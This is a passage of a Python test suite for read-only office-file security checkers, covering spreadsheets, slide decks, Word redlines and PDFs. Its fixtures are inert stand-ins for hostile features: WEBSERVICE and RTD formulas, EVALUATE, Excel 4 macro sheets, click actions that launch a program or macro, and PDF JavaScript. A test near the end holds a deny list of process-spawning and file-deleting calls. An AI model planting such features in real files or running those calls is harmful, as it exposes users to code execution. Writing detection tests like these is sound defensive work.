        pkg.rel("xl/externalLinks/externalLink1.xml", "externalLinkPath",
                "file:///C:/invented/%s.xlsx" % SECRET, external=True)
        path = pkg.save(self.path("links.xlsx"))
        _, result, out = self.check(path)
        found = codes(result)
        self.assertIn("external-workbook-links", found)
        self.assertEqual(found["external-externalLinkPath"]["severity"], "critical")
        self.assertNotIn(SECRET, out)

    def test_formula_listing(self):
        rows = '<row r="1">%s%s</row>' % (ob.cell("A1", "2", "1+1"), ob.cell("B1", "4", "A1*2"))
        path = ob.workbook([("S", rows, None)]).save(self.path("list.xlsx"))
        _, result, _ = self.check(path, "--formulas")
        self.assertEqual(codes(result)["formula-cells"]["count"], 2)
        self.assertEqual(result["formula_cells"], ["sheet 1 A1", "sheet 1 B1"])
        _, result, _ = self.check(path, "--formulas", "--allow-values")
        self.assertIn("sheet 1 (S) B1: A1*2", result["formula_cells"])

    def test_findings_are_capped(self):
        rows = "".join('<row r="%d">%s</row>' % (i, '<c r="A%d" t="e"><v>#N/A</v></c>' % i) for i in range(1, 4))
        sheets = [("S%d" % i, rows, "hidden") for i in range(1, 8)]
        path = ob.workbook(sheets).save(self.path("many.xlsx"))
        _, result, _ = self.check(path, "--max-findings", "3")
        self.assertEqual(len(result["findings"]), 3)
        self.assertGreater(result["dropped"], 0)

    def test_quoted_sheet_names_and_workbook_names_are_distinguished(self):
        rows = '<row r="1">%s%s%s</row>' % (
            ob.cell("A1", "0", '\'a"b\'!A1+INDIRECT("A2")'),
            ob.cell("B1", "0", "'INDIRECT(x'!A1"),
            ob.cell("C1", "0", "'it''s [x]'!A1+'C:\\invented\\[Book.xlsx]S'!A1"))
        path = ob.workbook([("S", rows, None)]).save(self.path("quoted.xlsx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1, result)
        found = codes(result)
        self.assertEqual(found["formula-indirect"]["count"], 1)
        self.assertIn("at A1", found["formula-indirect"]["note"])
        self.assertIn("C1", found["formula-another-workbook"]["note"])

    def test_structured_column_labels_keep_formula_tokens_separate(self):
        formula = "SUM(Inventory[[#This Row],[Budget '[draft']]])+INDIRECT(\"A2\")"
        self.assertEqual(office_check.formula_findings(formula), [("info", "INDIRECT")])

    def test_workbook_counts_declared_secondary_parts(self):
        pkg = ob.workbook([("S", "", None)])
        pkg.part("data/sources.xml", '<connections %s><connection id="1"/></connections>' % ob.S_NS,
                 "application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml")
        pkg.part("data/table.xml", '<queryTable %s name="Sample"/>' % ob.S_NS)
        pkg.rel("xl/workbook.xml", "connections", "/data/sources.xml")
        pkg.rel("xl/worksheets/sheet1.xml", "queryTable", "/data/table.xml")
        code, result, _ = self.check(pkg.save(self.path("data.xlsx")))
        self.assertEqual(code, 1, result)
        self.assertEqual(codes(result)["data-connections"]["count"], 1)
        self.assertEqual(codes(result)["query-tables"]["count"], 1)

    def test_evaluate_in_a_defined_name_is_a_call(self):
        names = '<definedName name="Sample">EVALUATE("1+1")</definedName>'
        path = ob.workbook([("S", "", None)], names).save(self.path("evaluate.xlsx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1, result)
        self.assertEqual(codes(result)["formula-evaluate"]["severity"], "critical")

    def test_table_formulas_are_read(self):
        pkg = ob.workbook([("S", "", None)])
        table = ob.HEAD + ('<table %s id="%%d" name="T%%d" ref="A1:A3"><tableColumns count="1">'
                           '<tableColumn id="1" name="C"><%%s>%%s</%%s></tableColumn></tableColumns></table>' % ob.S_NS)
        pkg.part("xl/tables/table1.xml", table % (1, 1, "calculatedColumnFormula",
                                                  '_xlfn.WEBSERVICE("https://q.invalid")', "calculatedColumnFormula"),
                 "application/vnd.openxmlformats-officedocument.spreadsheetml.table+xml")
        pkg.rel("xl/worksheets/sheet1.xml", "table", "../tables/table1.xml")
        # A second table under a name only its relationship gives away.
        pkg.part("xl/stash/t2.xml", table % (2, 2, "totalsRowFormula", 'RTD("invented.server",,"x")', "totalsRowFormula"),
                 "application/vnd.openxmlformats-officedocument.spreadsheetml.table+xml")
        pkg.rel("xl/worksheets/sheet1.xml", "table", "../stash/t2.xml")
        path = pkg.save(self.path("tables.xlsx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1, result)
        rows = {(f["code"], f["where"]): f for f in result["findings"]}
        self.assertIn("table formulas", rows[("formula-webservice", "xl/tables/table1.xml")]["note"])
        self.assertEqual(rows[("formula-rtd", "xl/stash/t2.xml")]["severity"], "critical")

    def test_excel4_macro_sheets_in_a_workbook_not_saved_as_macro_enabled(self):
        pkg = ob.workbook([("S", "", None)])
        sheet = ob.HEAD + '<xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main" %s><sheetData/></xm:macrosheet>' % ob.S_NS
        pkg.part("xl/macrosheets/sheet1.xml", sheet, "application/xml")
        pkg.part("xl/worksheets/sheet9.xml", sheet, "application/vnd.ms-excel.macrosheet+xml")
        pkg.part("xl/stash/m3.xml", sheet, "application/xml")
        pkg.rel("xl/workbook.xml", "http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet", "stash/m3.xml")
        path = pkg.save(self.path("xlm.xlsx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1, result)
        found = codes(result)["excel4-macro-sheet"]
        self.assertEqual(found["severity"], "critical")
        self.assertEqual(found["count"], 3)


class PowerPointChecks(Base):
    def test_hidden_slide_notes_off_slide_small_font_and_placeholder(self):
        first = ob.shape(2, 0, 0, 1000000, 1000000, "Invented title")
        second = (ob.shape(2, 8800000, 0, 1000000, 1000000, "Lorem ipsum filler")
                  + ob.shape(3, 0, 0, 1000000, 1000000, "Tiny", size=800))
        path = ob.deck([(first, False), (second, True)], notes_for=(1,)).save(self.path("deck.pptx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["hidden-slides"]["where"], "slides 2")
        self.assertEqual(found["speaker-notes"]["where"], "slides 1")
        self.assertEqual(found["off-slide-shape"]["where"], "slides 2")
        self.assertEqual(found["small-font"]["where"], "slides 2")
        self.assertEqual(found["placeholder-text"]["where"], "slides 2")
        self.assertNotIn("duplicate-shape-id", found)

    def test_clean_deck(self):
        path = ob.deck([(ob.shape(2, 0, 0, 1000000, 1000000), False)]).save(self.path("clean.pptx"))
        code, result, _ = self.check(path)
        self.assertEqual(code, 0, result)

    def test_declared_layout_and_notes_are_checked(self):
        pkg = ob.deck([("", False)])
        # These labels have no macro name, macro code, target or relationship id.
        layout = '<p:sldLayout %s><a:hlinkClick action="ppaction://macro"/></p:sldLayout>' % ob.P_NS
        notes = '<p:notes %s><a:hlinkMouseOver action="ppaction://macro"/></p:notes>' % ob.P_NS
        pkg.part("shared/layout.xml", layout,
                 "application/vnd.openxmlformats-officedocument.presentationml.slideLayout+xml")
        pkg.part("pages/notes.xml", notes)
        pkg.rel("ppt/slides/slide1.xml", "notesSlide", "/pages/notes.xml")
        code, result, _ = self.check(pkg.save(self.path("deck.pptx")))
        self.assertEqual(code, 1, result)
        self.assertEqual(codes(result)["macro-action"]["count"], 2)
        self.assertEqual(codes(result)["speaker-notes"]["count"], 1)

    def test_click_actions_that_start_a_program_or_run_a_macro(self):
        def box(sid, link):
            return ('<p:sp><p:nvSpPr><p:cNvPr id="%d" name="Box %d">%s</p:cNvPr><p:cNvSpPr/><p:nvPr/></p:nvSpPr>'
                    '<p:spPr/></p:sp>' % (sid, sid, link))
        shapes = (box(2, '<a:hlinkClick r:id="rId9" action="ppaction://program"/>')
                  + box(3, '<a:hlinkMouseOver r:id="" action="ppaction://macro?name=%s"/>' % SECRET)
                  + box(4, '<a:hlinkClick r:id="" action="ppaction://ole?verb=0"/>'))
        pkg = ob.deck([(shapes, False)])
        pkg.rel("ppt/slides/slide1.xml", "hyperlink", "file:///C:/invented/run.exe", external=True, rid="rId9")
        path = pkg.save(self.path("actions.pptx"))
        code, result, out = self.check(path)
        self.assertEqual(code, 1, result)
        found = codes(result)
        self.assertIn("click-runs-program", found)
        self.assertEqual(found["click-runs-program"]["severity"], "critical")
        self.assertEqual(found["macro-action"]["count"], 1)
        self.assertEqual(found["ole-action"]["count"], 1)
        self.assertNotIn(SECRET, out)
        _, _, out = self.check(path, "--allow-values")
        self.assertIn(SECRET, out)

    def test_macro_action_is_reported_when_info_fills_the_report(self):
        shapes = ('<p:sp><p:nvSpPr><p:cNvPr id="2" name="Box">'
                  '<a:hlinkClick r:id="" action="ppaction://macro?name=Invented"/>'
                  '</p:cNvPr><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr/></p:sp>')
        pkg = ob.deck([(shapes, False)])
        pkg.rel("ppt/slides/slide1.xml", "hyperlink", "https://pages.invalid/", external=True)
        path = pkg.save(self.path("capped.pptx"))
        code, result, _ = self.check(path, "--max-findings", "1")
        self.assertEqual(code, 1, result)
        self.assertIn("macro-action", codes(result))


class Redline(Base):
    def doc(self, name, body, comments=None):
        pkg = ob.word(body)
        if comments:
            ob.add_comments(pkg, comments)
        return pkg.save(self.path(name))

    def compare(self, original, edited, *extra):
        code, out, err = run("redline_check.py", os.path.basename(original), os.path.basename(edited),
                             "--root", self.dir, "--json", *extra, cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out), out

    def original(self):
        return self.doc("a.docx", "<w:p>%s%s%s</w:p>" % (run_text("Stored at "), run_text(SECRET), run_text(" degrees.")))

    def test_every_edit_tracked(self):
        a = self.original()
        b = self.doc("b.docx", "<w:p>%s%s%s%s</w:p>" % (run_text("Stored at "), dele(SECRET, cid=1),
                                                         ins("five", cid=2), run_text(" degrees.")))
        before = (sha(a), sha(b))
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 0, result)
        self.assertEqual(codes(result)["new-tracked-changes"]["count"], 2)
        self.assertEqual((sha(a), sha(b)), before)

    def test_untracked_edit_is_found_without_showing_text(self):
        a = self.original()
        b = self.doc("b.docx", "<w:p>%s%s%s</w:p>" % (run_text("Stored at "), run_text("five"), run_text(" degrees.")))
        code, result, out = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertIn("paragraphs: original 1, edited 1", codes(result)["untracked-edit"]["note"])
        self.assertNotIn(SECRET, out)
        self.assertNotIn("five", out)
        _, result, out = self.compare(a, b, "--allow-values")
        self.assertIn("[-%s -]{+five +}" % SECRET, codes(result)["untracked-edit"]["values"][0])

    def test_redline_word_preview_is_opt_in_and_bounded(self):
        original = self.doc("before.docx", ob.para("The sample looks blue."))
        edited = self.doc("after.docx", ob.para("The sample looks green."))
        with mock.patch.object(redline_check, "word_view", side_effect=AssertionError("unexpected word view")):
            result = redline_check.compare(original, edited, self.dir)
        self.assertNotIn("values", codes(result)["untracked-edit"])
        for cap in ("MAX_WORD_VIEW_CHARS", "MAX_WORD_VIEW_PAIRS"):
            with self.subTest(cap=cap), mock.patch.object(redline_check, cap, 8):
                result = redline_check.compare(original, edited, self.dir, allow_values=True)
            self.assertEqual(result["exit"], 1)
            self.assertEqual(codes(result)["untracked-edit"]["values"], [redline_check.LARGE_WORD_VIEW])

    def test_author_must_match(self):
        a = self.original()
        b = self.doc("b.docx", "<w:p>%s%s%s%s</w:p>" % (run_text("Stored at "), dele(SECRET, cid=1),
                                                         ins("five", cid=2), run_text(" degrees.")))
        code, result, _ = self.compare(a, b, "--author", "Bea Invented")
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["change-by-another-author"]["count"], 2)

    def test_change_without_author(self):
        a = self.original()
        b = self.doc("b.docx", '<w:p>%s<w:ins w:id="4"><w:r><w:t>new</w:t></w:r></w:ins>%s%s</w:p>'
                     % (run_text("Stored at "), run_text(SECRET), run_text(" degrees.")))
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["change-without-author"]["count"], 1)

    def test_rewritten_change_of_the_original_counts(self):
        a = self.doc("a.docx", "<w:p>%s%s</w:p>" % (run_text("Kept "), ins("alpha", cid=1)))
        b = self.doc("b.docx", "<w:p>%s%s</w:p>" % (run_text("Kept "), ins("omega", cid=1)))
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertIn("untracked-edit", codes(result))

    def test_page_number_field_is_compared_by_name(self):
        page = '<w:p><w:fldSimple w:instr=" PAGE "><w:r><w:t>%d</w:t></w:r></w:fldSimple></w:p>'
        a = self.doc("a.docx", ob.para("Body") + page % 3)
        b = self.doc("b.docx", ob.para("Body") + page % 4)
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 0, result)

    def test_field_and_hidden_text_changes(self):
        a = self.doc("a.docx", '<w:p><w:fldSimple w:instr=" DATE "><w:r><w:t>d</w:t></w:r></w:fldSimple></w:p>')
        b = self.doc("b.docx", '<w:p><w:fldSimple w:instr=\' INCLUDETEXT "x.invalid" \'><w:r><w:t>d</w:t></w:r></w:fldSimple></w:p>'
                     '<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:t></w:t></w:r></w:p>')
        code, result, out = self.compare(a, b)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertIn("field-instruction-changed", found)
        self.assertIn("hidden-text-changed", found)
        self.assertNotIn("x.invalid", out)

    def test_existing_comment_rewritten(self):
        a = self.doc("a.docx", ob.para("Body"), [("0", "Ada Example", "first")])
        b = self.doc("b.docx", ob.para("Body"), [("0", "Ada Example", "changed")])
        code, result, _ = self.compare(a, b)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["existing-comment-changed"]["count"], 1)

    def test_refuses_a_workbook(self):
        a = self.original()
        b = ob.workbook([("S", "", None)]).save(self.path("b.xlsx"))
        code, out, _ = run("redline_check.py", "a.docx", "b.xlsx", "--root", self.dir, cwd=self.dir)
        self.assertEqual(code, 2)
        self.assertIn("not a Word document", out)


class PdfChecks(Base):
    def pdf(self, name, *args, **kw):
        return ob.pdf(self.path(name), *args, **kw)

    def scan(self, path, *extra):
        code, out, err = run("pdf_check.py", os.path.basename(path), "--root", self.dir, "--json", *extra,
                             cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out), out

    def test_clean(self):
        path = self.pdf("clean.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE])
        before = sha(path)
        code, result, _ = self.scan(path)
        self.assertEqual(code, 0, result)
        self.assertEqual(result["pages"], 1)
        self.assertIn("not an instruction", result["notice"])
        self.assertEqual(sha(path), before)

    def test_javascript_action_marker(self):
        catalog = b"<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>"
        path = self.pdf("js.pdf", [catalog, ob.PAGES, ob.PAGE, b"<< /S /JavaScript /JS () >>"])
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["javascript"]["severity"], "critical")
        self.assertEqual(found["open-action"]["severity"], "warning")

    def test_javascript_inside_a_compressed_object_stream(self):
        path = self.pdf("objstm.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE],
                        stream_objects=[b"<< /S /JavaScript /JS () >>"])
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["javascript"]["severity"], "critical")

    def test_hex_escaped_name_is_decoded(self):
        path = self.pdf("hex.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE, b"<< /S /#4Aava#53cript /#4AS () >>"])
        _, result, _ = self.scan(path)
        self.assertIn("javascript", codes(result))

    def test_encrypted_in_the_trailer(self):
        path = self.pdf("enc.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE, b"<< /Filter /Standard /V 4 >>"],
                        trailer=b"/Encrypt 4 0 R")
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        self.assertEqual(codes(result)["encrypted"]["severity"], "warning")

    def test_incremental_update(self):
        path = self.pdf("upd.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE], updates=1)
        code, result, _ = self.scan(path)
        self.assertEqual(code, 0)
        self.assertEqual(codes(result)["incremental-updates"]["count"], 1)

    def test_forms_redaction_fonts_and_information(self):
        objects = [ob.CATALOG, ob.PAGES, ob.PAGE,
                   b"<< /FT /Tx /T (field) >>",
                   b"<< /Type /Annot /Subtype /Redact /Rect [0 0 1 1] >>",
                   b"<< /Type /FontDescriptor /FontName /InventedSans >>",
                   b"<< /Type /Font /BaseFont /InventedSans /FontDescriptor 6 0 R >>",
                   b"<< /Author (%s) /Title (t) >>" % SECRET.encode()]
        path = self.pdf("forms.pdf", objects)
        code, result, out = self.scan(path)
        self.assertEqual(code, 1)
        found = codes(result)
        self.assertEqual(found["form-fields"]["count"], 1)
        self.assertEqual(found["unapplied-redaction"]["severity"], "warning")
        self.assertEqual(found["fonts-not-embedded"]["count"], 1)
        self.assertEqual(found["document-information"]["count"], 2)
        self.assertNotIn(SECRET, out)
        self.assertNotIn("InventedSans", out)
        _, _, out = self.scan(path, "--allow-values")
        self.assertIn("InventedSans", out)
        self.assertNotIn(SECRET, out)

    def test_not_a_pdf(self):
        path = self.path("no.pdf")
        with open(path, "w") as fh:
            fh.write("invented text, no header")
        code, result, _ = self.scan(path)
        self.assertEqual(code, 2)
        self.assertIn("not a PDF", result["refused"])

    def test_object_stream_is_opened_with_a_cap(self):
        filler = b"<< /Type /Filler /Pad (" + b" " * (33 * 1024 * 1024) + b") >>"
        path = self.pdf("bomb.pdf", [ob.CATALOG, ob.PAGES, ob.PAGE], stream_objects=[filler])
        self.assertLess(os.path.getsize(path), 1024 * 1024)
        code, result, _ = self.scan(path)
        self.assertEqual(code, 1)
        self.assertIn("only its start was read", codes(result)["not-fully-read"]["note"])

    def test_outside_the_root(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        path = ob.pdf(os.path.join(os.path.realpath(other.name), "away.pdf"), [ob.CATALOG, ob.PAGES, ob.PAGE])
        code, out, _ = run("pdf_check.py", path, "--root", self.dir, cwd=self.dir)
        self.assertEqual(code, 2)
        self.assertIn("outside", out)


class PdfFraming(Base):
    """Acceptance and rejection of PDF object and stream framing."""

    def scan(self, path):
        code, out, err = run("pdf_check.py", os.path.basename(path), "--root", self.dir, "--json", cwd=self.dir)
        self.assertEqual(err, "", err)
        return code, json.loads(out)

    def partial(self, result):
        return [f["note"] for f in result["findings"] if f["code"] == "not-fully-read"]

    def framed(self, data):
        """The object pass alone, in this process: its name counts and problems."""
        scan = pdf_check.Scan()
        pdf_check.read_objects(data, scan)
        return scan

    def test_a_valid_stream_after_long_whitespace_and_crlf(self):
        body = ob.stream_object(1, b"", b"abc").replace(b">>\nstream\n", b">>" + b" " * 300 + b"stream\r\n")
        self.assertEqual(len(self.framed(b"%PDF-1.7\n" + body).framed), 1)
        code, result = self.scan(ob.raw_pdf(self.path("whitespace.pdf"), body))
        self.assertEqual(code, 0, result)

    def test_nested_pdf_values_and_top_level_stream_metadata(self):
        packed = zlib.compress(b"BT (Invented text) Tj ET")
        body = ob.stream_object(1, b"/Fixture [ /Plain 2 << /Length 17 /Filter /Other >> ] "
                                   b"/Filter [/FlateDecode] /DecodeParms [null]", packed)
        code, result = self.scan(ob.raw_pdf(self.path("nested.pdf"), body))
        self.assertEqual(code, 0, result)
        self.assertEqual(self.partial(result), [])

    def test_unbalanced_pdf_containers_report_incomplete_read(self):
        for name, value in (("array", b"<< /Kids [2 0 R >>"), ("dict", b"[<< /Count 0 ]")):
            with self.subTest(name=name):
                body = b"1 0 obj\n" + value + b"\nendobj\n"
                code, result = self.scan(ob.raw_pdf(self.path(name + ".pdf"), body))
                self.assertEqual(code, 1, result)
                self.assertTrue(self.partial(result), result)

    def test_duplicate_pdf_dictionary_key_reports_incomplete_read(self):
        body = b"1 0 obj << /Pages 2 0 R /Count 0 /Count 1 >> endobj"
        code, result = self.scan(ob.raw_pdf(self.path("duplicate.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertTrue(self.partial(result), result)

    def test_stream_without_eol_stays_in_the_object(self):
        body = b"1 0 obj << /Length 0 >> stream endstream endobj"
        code, result = self.scan(ob.raw_pdf(self.path("no-eol.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.MISPLACED_STREAM, self.partial(result))

    def test_an_object_stream_known_by_first_and_n(self):
        objects = b"<< /Type /Fixture >>"
        head = b"7 0\n"
        packed = zlib.compress(head + objects)
        body = (b"1 0 obj << /Type /Catalog >> endobj\n"
                + ob.stream_object(2, b"/N 1 /First %d /Filter /FlateDecode" % len(head), packed))
        code, result = self.scan(ob.raw_pdf(self.path("firstn.pdf"), body))
        self.assertEqual(code, 0, result)
        scan = self.framed(b"%PDF-1.7\n" + body)
        self.assertEqual(scan.name_counts[b"Fixture"], 1)
        self.assertNotIn("names-outside-objects", codes(result))

    def test_missing_endstream(self):
        body = b"1 0 obj << /Type /Catalog >> endobj\n2 0 obj << /Length 10 >>\nstream\n0123456789\n"
        code, result = self.scan(ob.raw_pdf(self.path("noend.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.NO_ENDSTREAM, self.partial(result))

    def test_wrong_length(self):
        for payload, length in ((b"invented body bytes", 5), (b"abc  ", 3)):
            with self.subTest(payload=payload):
                body = (b"1 0 obj << /Type /Catalog >> endobj\n"
                        + ob.stream_object(2, b"", payload, length=length))
                code, result = self.scan(ob.raw_pdf(self.path("length.pdf"), body))
                self.assertEqual(code, 1, result)
                self.assertEqual(self.partial(result), [pdf_check.BAD_LENGTH])

    def test_endstream_prefix_does_not_end_a_stream(self):
        body = ob.stream_object(1, b"", b"abc").replace(b"endstream\n", b"endstreamSuffix\n")
        code, result = self.scan(ob.raw_pdf(self.path("prefix.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.NO_ENDSTREAM, self.partial(result))

    def test_indirect_length_is_checked(self):
        right = (b"1 0 obj << /Type /Catalog >> endobj\n" + ob.stream_object(2, b"", b"abcdefgh", length="3 0 R")
                 + b"3 0 obj 8 endobj\n")
        code, result = self.scan(ob.raw_pdf(self.path("indirect.pdf"), right))
        self.assertEqual(code, 0, result)
        wrong = right.replace(b"3 0 obj 8 endobj", b"3 0 obj 4 endobj")
        code, result = self.scan(ob.raw_pdf(self.path("indirect-wrong.pdf"), wrong))
        self.assertEqual(code, 1, result)
        self.assertEqual(self.partial(result), [pdf_check.BAD_LENGTH])

    def test_unresolved_indirect_length_is_partial(self):
        body = ob.stream_object(1, b"", b"abc", length="2 0 R")
        code, result = self.scan(ob.raw_pdf(self.path("unresolved.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.UNKNOWN_LENGTH, self.partial(result))

    def test_missing_endobj(self):
        body = b"1 0 obj << /Type /Catalog >>\n2 0 obj << /Type /Pages /Count 0 >> endobj"
        code, result = self.scan(ob.raw_pdf(self.path("noendobj.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.NO_ENDOBJ, self.partial(result))

    def test_stream_keyword_after_a_comment_is_not_a_stream(self):
        body = b"1 0 obj << /Length 4 >> % invented\nstream\nabcd\nendstream\nendobj"
        code, result = self.scan(ob.raw_pdf(self.path("comment.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.MISPLACED_STREAM, self.partial(result))

    def test_object_stream_with_a_predictor(self):
        objects = b"<< /Type /Fixture >>"
        head = b"4 0\n"
        packed = zlib.compress(head + objects)
        for params in (b"/DecodeParms << /Predictor 12 /Columns 5 >>",
                       b"/DecodeParms << /#50redictor 12 /Columns 5 >>",
                       b"/Decode#50arms 3 0 R"):
            with self.subTest(params=params):
                body = (b"1 0 obj << /Type /Catalog >> endobj\n"
                        + ob.stream_object(2, b"/Type /ObjStm /N 1 /First %d /Filter /FlateDecode " % len(head)
                                           + params, packed))
                code, result = self.scan(ob.raw_pdf(self.path("predictor.pdf"), body))
                self.assertEqual(code, 1, result)
                self.assertTrue(any("predictor" in n for n in self.partial(result)), result)

    def test_object_stream_cut_short(self):
        objects = b"<< /Type /Font /Subtype /Type1 /BaseFont /Invented >>" * 40
        head = b"4 0\n"
        packed = zlib.compress(head + objects)[:-12]
        body = (b"1 0 obj << /Type /Catalog >> endobj\n"
                + ob.stream_object(2, b"/Type /ObjStm /N 1 /First %d /Filter /FlateDecode" % len(head), packed))
        code, result = self.scan(ob.raw_pdf(self.path("cut.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn("an object stream cut short; only its start was read", self.partial(result))

    def test_compressed_stream_cut_short(self):
        packed = zlib.compress(b"invented content stream text " * 50)[:-12]
        body = (b"1 0 obj << /Type /Catalog >> endobj\n"
                + ob.stream_object(2, b"/Filter /FlateDecode", packed))
        code, result = self.scan(ob.raw_pdf(self.path("cutstream.pdf"), body))
        self.assertEqual(code, 1, result)
        self.assertIn(pdf_check.STREAM_CUT, self.partial(result))

    def test_a_stream_that_hits_the_cap_is_partial(self):
        packed = zlib.compress(b"a" * 128)
        body = ob.stream_object(1, b"/Filter /FlateDecode", packed)
        path = ob.raw_pdf(self.path("cap.pdf"), body)
        with mock.patch.object(pdf_check, "MAX_STREAM", 128):
            result = pdf_check.check(path, self.dir)
        self.assertEqual(result["exit"], 1, result)
        self.assertIn(pdf_check.STREAM_CAPPED, self.partial(result))

    def test_inflation_budgets_report_a_partial_read(self):
        plain = b"4 0\n<< /Type /Fixture /Pad (" + b"x" * 128 + b") >>"
        packed = zlib.compress(plain)
        body = ob.stream_object(1, b"/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", packed)
        path = ob.raw_pdf(self.path("budget.pdf"), body)
        output = io.StringIO()
        with mock.patch.object(pdf_check, "MAX_INFLATED", 64), \
                mock.patch.object(pdf_check, "MAX_SCAN_INFLATED", 128, create=True), \
                contextlib.redirect_stdout(output):
            exit_code = pdf_check.main([path, "--root", self.dir, "--json"])
        result = json.loads(output.getvalue())
        self.assertEqual(exit_code, 1, result)
        self.assertIn(pdf_check.OBJECT_STREAM_BUDGET, self.partial(result))
        self.assertIn(pdf_check.STREAM_BUDGET, self.partial(result))

    def test_media_3d_reset_and_named_actions(self):
        body = (b"1 0 obj << /Type /Catalog /Names << /JavaScript 9 0 R >> >> endobj\n"
                b"2 0 obj << /S /Rendition /R 3 0 R >> endobj\n"
                b"3 0 obj << /Type /Annot /Subtype /3D /3DD 4 0 R >> endobj\n"
                b"4 0 obj << /Type /3D /Subtype /U3D >> endobj\n"
                b"5 0 obj << /S /ResetForm >> endobj\n"
                b"6 0 obj << /S /Named /N /Print >> endobj\n"
                b"7 0 obj << /Type /Annot /Subtype /Sound >> endobj\n"
                b"8 0 obj << /Type /Annot /Subtype /Movie >> endobj\n"
                b"9 0 obj << /Subtype /PRC >> endobj")
        code, result = self.scan(ob.raw_pdf(self.path("media.pdf"), body))
        self.assertEqual(code, 1, result)
        found = codes(result)
        self.assertIn("rich-media", found)
        self.assertEqual(found["rich-media"]["severity"], "warning")
        self.assertEqual(found["rich-media"]["count"], 3)
        self.assertEqual(found["3d-artwork"]["severity"], "warning")
        self.assertEqual(found["3d-artwork"]["count"], 4)
        self.assertEqual(found["reset-form"]["severity"], "info")
        self.assertEqual(found["named-action"]["severity"], "info")

    def test_a_clean_file_reads_whole(self):
        packed = zlib.compress(b"BT /F1 12 Tf (Invented line) Tj ET")
        body = (b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
                b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
                b"3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj\n"
                + ob.stream_object(4, b"/Filter /FlateDecode", packed)
                + ob.stream_object(5, b"", b"invented uncompressed stream (with) <odd> bytes % endobj"))
        code, result = self.scan(ob.raw_pdf(self.path("whole.pdf"), body))
        self.assertEqual(code, 0, result)
        self.assertEqual(self.partial(result), [])


class SourceRules(unittest.TestCase):
    """The commands read files and print; they start nothing and contact nothing."""

    # Every module the commands may import. Anything else, a process, network or
    # foreign-code module included, fails this test.
    ALLOWED_MODULES = {"__future__", "_ooxml", "argparse", "bisect", "collections", "difflib", "hashlib", "json", "os",
                       "posixpath", "re", "stat", "struct", "sys", "unicodedata", "xml", "zipfile", "zlib"}
    # Calls that parse XML. Only _ooxml.parse_xml, which refuses a document type, may make them.
    XML_PARSING = {"fromstring", "fromstringlist", "XML", "XMLID", "XMLParser", "XMLPullParser", "iterparse",
                   "parse", "parseString", "ParserCreate", "Parse", "ParseFile", "TreeBuilder"}
    BANNED_CALLS = {"exec", "eval", "compile", "__import__"}
    BANNED_OS_CALLS = {"system", "popen", "spawnv", "spawnl", "execv", "execl", "fork", "remove", "unlink",
                       "rmdir", "rename", "replace", "chmod", "makedirs", "mkdir", "symlink", "truncate"}

    def sources(self):
        for name in sorted(os.listdir(SCRIPTS)):
            if name.endswith(".py"):
                with open(os.path.join(SCRIPTS, name), encoding="utf-8") as fh:
                    yield name, ast.parse(fh.read())

    def test_no_process_network_or_write_calls(self):
        seen = 0
        for name, tree in self.sources():
            seen += 1
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        self.assertIn(alias.name.split(".")[0], self.ALLOWED_MODULES, name)
                elif isinstance(node, ast.ImportFrom):
                    self.assertIn((node.module or "").split(".")[0], self.ALLOWED_MODULES, name)
                elif isinstance(node, ast.Call):
                    func = node.func
                    where = "%s line %d" % (name, node.lineno)
                    if isinstance(func, ast.Name):
                        self.assertNotIn(func.id, self.BANNED_CALLS, where)
                    if isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name) and func.value.id == "os":
                        self.assertNotIn(func.attr, self.BANNED_OS_CALLS, where)
                    called = func.attr if isinstance(func, ast.Attribute) else getattr(func, "id", "")
                    if called in ("open", "ZipFile") and len(node.args) > 1:
                        mode = node.args[1]
                        self.assertTrue(isinstance(mode, ast.Constant) and mode.value in ("r", "rb"),
                                        "%s opens a file for writing" % where)
                    for kw in node.keywords:
